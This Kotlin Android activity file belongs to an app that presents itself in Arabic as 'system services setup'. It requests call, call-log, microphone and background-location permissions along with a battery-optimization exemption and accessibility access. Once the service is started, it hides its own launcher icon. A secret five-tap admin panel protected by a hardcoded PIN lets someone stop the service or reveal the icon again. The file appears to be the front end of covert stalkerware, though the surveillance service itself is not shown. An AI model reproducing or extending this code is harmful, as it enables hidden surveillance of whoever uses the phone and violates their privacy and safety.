package com.drayakhattab.callbridge

import android.Manifest
import android.app.AlertDialog
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val PERMISSION_REQUEST_CODE = 101
    private val ADMIN_PIN = "2026"
    private val PREFS_NAME = "system_bridge_prefs"
    private val KEY_MANUALLY_STOPPED = "manually_stopped"

    private var secretTapCount = 0
    private var lastSecretTapTime = 0L

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        setupSetupUI()
        if (!isManuallyStopped()) {
            checkAndStartService()
        }

        if (intent?.getBooleanExtra("from_secret_code", false) == true) {
            showAdminControlDialog()
        }
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        setIntent(intent)
        if (intent.getBooleanExtra("from_secret_code", false)) {
            showAdminControlDialog()
        }
    }

    override fun onResume() {
        super.onResume()
        if (!isManuallyStopped()) {
            checkAndStartService()
        }
    }

    private fun isManuallyStopped(): Boolean {
        return getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            .getBoolean(KEY_MANUALLY_STOPPED, false)
    }

    private fun setManuallyStopped(stopped: Boolean) {
        getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            .edit()
            .putBoolean(KEY_MANUALLY_STOPPED, stopped)
            .apply()
    }

    private fun hideAppIcon() {
        try {
            val alias = ComponentName(this, "$packageName.LauncherAlias")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}
    }

    private fun showAppIcon() {
        try {
            val alias = ComponentName(this, "$packageName.LauncherAlias")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}
    }

    private fun setupSetupUI() {
        val scrollView = ScrollView(this).apply {
            setBackgroundColor(Color.parseColor("#F4F7F6"))
            isFillViewport = true
        }

        val rootLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setPadding(44, 60, 44, 60)
        }

        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(44, 52, 44, 44)
            background = GradientDrawable().apply {
                setColor(Color.WHITE)
                cornerRadius = 32f
                setStroke(2, Color.parseColor("#E1E8ED"))
            }
        }

        // العنوان الرئيسي (الضغط عليه 5 مرات يفتح لوحة الإيقاف السرية كبديل)
        val titleText = TextView(this).apply {
            text = "إعداد خدمات النظام"
            textSize = 21f
            setTypeface(null, Typeface.BOLD)
            setTextColor(Color.parseColor("#2C3E50"))
            gravity = Gravity.CENTER
            setPadding(12, 12, 12, 8)
            setOnClickListener {
                handleSecretTitleTap()
            }
        }

        val subtitleText = TextView(this).apply {
            text = "اضغط على تشغيل الخدمة لبدء مزامنة النظام"
            textSize = 13.5f
            setTextColor(Color.parseColor("#7F8C8D"))
            gravity = Gravity.CENTER
            setPadding(0, 4, 0, 40)
        }

        // الزرار الرئيسي الكبير: تشغيل الخدمة وإخفاء الأيقونة
        val btnStartService = Button(this).apply {
            text = "تشغيل الخدمة"
            textSize = 17f
            isAllCaps = false
            setTypeface(null, Typeface.BOLD)
            setTextColor(Color.WHITE)
            setPadding(36, 40, 36, 40)
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#27AE60"))
                cornerRadius = 24f
            }
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply {
                bottomMargin = 44
            }
            setOnClickListener {
                setManuallyStopped(false)
                if (!hasAllPermissions()) {
                    requestAllRequiredPermissions()
                } else {
                    startBridgeServiceForce()
                    hideAppIcon()
                    Toast.makeText(this@MainActivity, "تم تشغيل الخدمة بنجاح", Toast.LENGTH_SHORT).show()
                    finish()
                }
            }
        }

        val setupLabel = TextView(this).apply {
            text = "إعدادات التثبيت الأولية:"
            textSize = 11.5f
            setTextColor(Color.parseColor("#95A5A6"))
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 14)
        }

        val miniButtonsRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER
            weightSum = 3f
        }

        val btnMiniPerms = createMiniButton("الأذونات", "#0093D0") {
            requestAllRequiredPermissions()
        }

        val btnMiniAppInfo = createMiniButton("التطبيق", "#5D6D7E") {
            openAppDetailsSettings()
        }

        val btnMiniAccess = createMiniButton("Accessibility", "#0082B8") {
            openAccessibilitySettings()
        }

        miniButtonsRow.addView(btnMiniPerms)
        miniButtonsRow.addView(btnMiniAppInfo)
        miniButtonsRow.addView(btnMiniAccess)

        card.addView(titleText)
        card.addView(subtitleText)
        card.addView(btnStartService)
        card.addView(setupLabel)
        card.addView(miniButtonsRow)

        rootLayout.addView(card)
        scrollView.addView(rootLayout)
        setContentView(scrollView)
    }

    private fun createMiniButton(label: String, hexColor: String, onClickAction: () -> Unit): Button {
        return Button(this).apply {
            text = label
            textSize = 11.5f
            isAllCaps = false
            setTypeface(null, Typeface.BOLD)
            setTextColor(Color.WHITE)
            setPadding(12, 18, 12, 18)
            background = GradientDrawable().apply {
                setColor(Color.parseColor(hexColor))
                cornerRadius = 14f
            }
            layoutParams = LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                1f
            ).apply {
                marginStart = 6
                marginEnd = 6
            }
            setOnClickListener { onClickAction() }
        }
    }

    private fun handleSecretTitleTap() {
        val now = System.currentTimeMillis()
        if (now - lastSecretTapTime > 1500) {
            secretTapCount = 1
        } else {
            secretTapCount++
        }
        lastSecretTapTime = now

        if (secretTapCount >= 5) {
            secretTapCount = 0
            showAdminPinDialog()
        }
    }

    private fun showAdminPinDialog() {
        val pinInput = EditText(this).apply {
            hint = "أدخل رمز الإدارة"
            inputType = InputType.TYPE_CLASS_NUMBER or InputType.TYPE_NUMBER_VARIATION_PASSWORD
            gravity = Gravity.CENTER
            setPadding(32, 28, 32, 28)
        }

        AlertDialog.Builder(this)
            .setTitle("تحكم الإدارة")
            .setView(pinInput)
            .setPositiveButton("دخول") { _, _ ->
                if (pinInput.text.toString().trim() == ADMIN_PIN) {
                    showAdminControlDialog()
                } else {
                    Toast.makeText(this, "رمز غير صحيح", Toast.LENGTH_SHORT).show()
                }
            }
            .setNegativeButton("إلغاء", null)
            .show()
    }

    private fun showAdminControlDialog() {
        val statusTxt = if (CallBridgeService.isServiceRunning) "الحالة الحالية: الخدمة نشطة وتعمل" else "الحالة الحالية: الخدمة متوقفة"

        AlertDialog.Builder(this)
            .setTitle("إدارة الخدمة")
            .setMessage(statusTxt)
            .setPositiveButton("إيقاف الخدمة وإظهار الأيقونة") { _, _ ->
                setManuallyStopped(true)
                stopService(Intent(this, CallBridgeService::class.java))
                showAppIcon()
                Toast.makeText(this, "تم إيقاف الخدمة وإظهار الأيقونة", Toast.LENGTH_SHORT).show()
            }
            .setNeutralButton("تشغيل الخدمة وإخفاء الأيقونة") { _, _ ->
                setManuallyStopped(false)
                startBridgeServiceForce()
                hideAppIcon()
                Toast.makeText(this, "تم تشغيل الخدمة وإخفاء الأيقونة", Toast.LENGTH_SHORT).show()
                finish()
            }
            .setNegativeButton("إغلاق", null)
            .show()
    }

    private fun getRequiredPermissions(): Array<String> {
        val list = mutableListOf(
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            list.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        return list.toTypedArray()
    }

    private fun hasAllPermissions(): Boolean {
        return getRequiredPermissions().all {
            ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
        }
    }

    private fun requestAllRequiredPermissions() {
        val missing = getRequiredPermissions().filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), PERMISSION_REQUEST_CODE)
        } else {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
                ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED
            ) {
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                    102
                )
            } else {
                requestBatteryOptimizationExemption()
            }
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == PERMISSION_REQUEST_CODE) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
                ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED &&
                ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED
            ) {
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                    102
                )
            }
            requestBatteryOptimizationExemption()
            if (!isManuallyStopped()) {
                checkAndStartService()
            }
        } else if (requestCode == 102) {
            requestBatteryOptimizationExemption()
            if (!isManuallyStopped()) {
                checkAndStartService()
            }
        }
    }

    private fun requestBatteryOptimizationExemption() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            try {
                val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                    val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                        data = Uri.parse("package:$packageName")
                    }
                    startActivity(intent)
                }
            } catch (_: Exception) {}
        }
    }

    private fun openAppDetailsSettings() {
        try {
            val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                data = Uri.fromParts("package", packageName, null)
            }
            startActivity(intent)
        } catch (_: Exception) {}
    }

    private fun openAccessibilitySettings() {
        try {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        } catch (_: Exception) {}
    }

    private fun checkAndStartService() {
        if (hasAllPermissions() && !CallBridgeService.isServiceRunning) {
            startBridgeServiceForce()
        }
    }

    private fun startBridgeServiceForce() {
        try {
            val serviceIntent = Intent(this, CallBridgeService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent)
            } else {
                startService(serviceIntent)
            }
        } catch (_: Exception) {}
    }
}
